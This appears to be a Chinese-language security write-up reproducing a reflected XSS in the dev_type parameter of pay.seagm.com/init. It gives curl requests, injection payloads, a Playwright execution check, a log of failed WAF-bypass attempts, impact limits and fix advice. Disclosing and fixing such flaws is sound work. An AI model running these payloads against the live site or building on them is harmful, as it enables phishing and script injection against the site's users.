# pay.seagm.com /init — dev_type 反射型 JS 字符串逃逸

## 前置条件
- pay.seagm.com 公网可达（Cloudflare 前置）。平台记录代理对该主机 HTTPS 握手间歇 EOF → 必须 `curl --noproxy '*'` 直连；串行 ≥1s，带普通浏览器 UA。
- 无需账号 / Cookie / 签名：**任意非空 payment-token**（32 hex 即可）都能渲染出支付提示页
  （200，约 16.9KB，"System prompts" / "This payment link has already been expired..."）。
- sink 位置：页面内联 JS 中 **两处** `var app_display = '<dev_type>';`
  —— 一处在 `function paymentBack`，一处在 `div.btc` 的 click 委托处理器内。
  因此注入的代码**不在页面加载时执行，必须等用户点击页面上的 "Go Back"（`#btw_handle a`）**。

## 步骤 1 — 基线：确认入口可公开构造
```bash
curl -sS --noproxy '*' -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36" \
  "https://pay.seagm.com/init?payment-token=0123456789abcdef0123456789abcdef" \
  -o base.html -w '%{http_code} %{size_download}\n'
# 期望 200 / ~16892B，正文含 "System prompts" 与 expired 文案
grep -n "app_display" base.html
```

## 步骤 2 — 反射判据：单引号是否被编码
```bash
curl -sS --noproxy '*' \
  -G "https://pay.seagm.com/init" \
  --data-urlencode "payment-token=0123456789abcdef0123456789abcdef" \
  --data-urlencode "dev_type=';document.title='PAYMARK';//" \
  -o inj.html -w '%{http_code} %{size_download}\n'

grep -n "app_display" inj.html
# 命中（本环境实测）：
#   var app_display = '';document.title='PAYMARK';//';
#   （两处，均为裸单引号，无 &#039;）
```

对照 —— 同参数在兄弟页已被实体编码（说明 sink 是 /init 专属，别在 /select 上误判）：
```bash
curl -sS --noproxy '*' -G "https://pay.seagm.com/select" \
  --data-urlencode "trade_id=95524218" --data-urlencode "mch_code=seagm" \
  --data-urlencode "dev_type=';MARKSS;//" | grep -n app_display
#   var app_display = '&#039;;MARKSS;//';     ← 已转义

curl -sS --noproxy '*' -G "https://pay.seagm.com/" \
  --data-urlencode "dev_type=';MARKRR;//" | grep -n app_display
#   var app_display = '&#039;;MARKRR;//';     ← 已转义
```

## 步骤 3 — 执行验证（Playwright / headless Chromium）
关键点：**不 click 就什么都不发生**；且页面默认行为是跳回 www.seagm.com，
必须在 capture 阶段 preventDefault 掉跳转，才能观察到同源执行。

```python
from playwright.sync_api import sync_playwright

URL = ("https://pay.seagm.com/init?payment-token=0123456789abcdef0123456789abcdef"
       "&dev_type=%27%3Bwindow.ARTXFLAG%3D%27YES%27%3B%2F%2F")

with sync_playwright() as p:
    b = p.chromium.launch()
    pg = b.new_page()
    pg.goto(URL, wait_until="domcontentloaded")
    print("title_before =", pg.title())
    print("flag_before  =", pg.evaluate("window.ARTXFLAG"))      # null

    # 阻止 "Go Back" 跳出站外，只保留页面内的 click 处理器执行
    pg.evaluate("""
      document.addEventListener('click', e => e.preventDefault(), true);
    """)
    pg.click("#btw_handle a")
    pg.wait_for_timeout(300)

    print("flag_after   =", pg.evaluate("window.ARTXFLAG"))      # "YES"
    print("url_after    =", pg.url)                              # 仍在 pay.seagm.com
    b.close()
```

基线（不带 dev_type）：`title = "Payment Center | SEA Gamer Mall"`、`flag = null`、`div.btc` 上的 jQuery handler 存在。
改 `document.title` 变体：`dev_type=';document.title='ARTXPAYMARK';//` → click 后 title 变为 ARTXPAYMARK。

## 失败时的常见原因（都已踩过，别重复）
1. **不点 "Go Back" 就不执行** —— 载荷在函数体 / 事件处理器内，页面加载阶段零副作用。
   直接 curl 看不到执行 = 正常，不是没反射。
2. **`</script>` 家族全部被 Cloudflare WAF 403**：大小写、空白、`/x>` 等变体一律 4828B 拦截页。
3. **长参数 / body padding 绕 WAF 失败**：9KB 级 padding GET 403、POST 500/0B。
4. **花括号逃逸 `'; } } window.X=1; /*` 会整段 SyntaxError**：原样反射但 `/*` 未闭合，
   `node --check` 报 Invalid token，浏览器里整块脚本不执行 → 变量恒 null。
   **先本地 `node --check` 校验载荷语法**，否则会把"载荷写错"误判成"不可利用"。
5. 换目标时先跑 /select、/ 的对照：若那边也裸反射，说明是全局模板问题；只有 /init 裸反射才是本条。

## 影响边界（别夸大）
- `/init` 对过期 token 渲染的是**静态提示页**：响应**无 Set-Cookie**、无订单/会话数据；
  会员 Cookie `seagm_store_id` 为 HttpOnly，JS 读不到 → 拿不到会话劫持。
- 用自造 guest 店铺建真单后，真实收卡页在 `/airwallex/card/payment`（~41KB，无 `app_display` sink，
  dev_type 直接 302 不反射）→ 敏感支付页不在本 sink 上。
- 对 `/init` 其余 24 个候选参数（trade_id / mch_code / lang / return_url / order_id …）做反射测试，仅 `dev_type` 反射。
- 现实上限：在受信任的 pay.seagm.com 源上伪造/篡改提示页做钓鱼或社工点击（可执行任意同源 JS、改 DOM、发同源请求）。

## 修复建议
- `dev_type` 白名单校验（只允许 web / ios / android）；
- `app_display` 改为 `data-` 属性 + `json_encode` 输出，不要拼进单引号字面量；
- 清理 `paymentBack` 与 click 处理器里重复的两处 `app_display` 拼接。
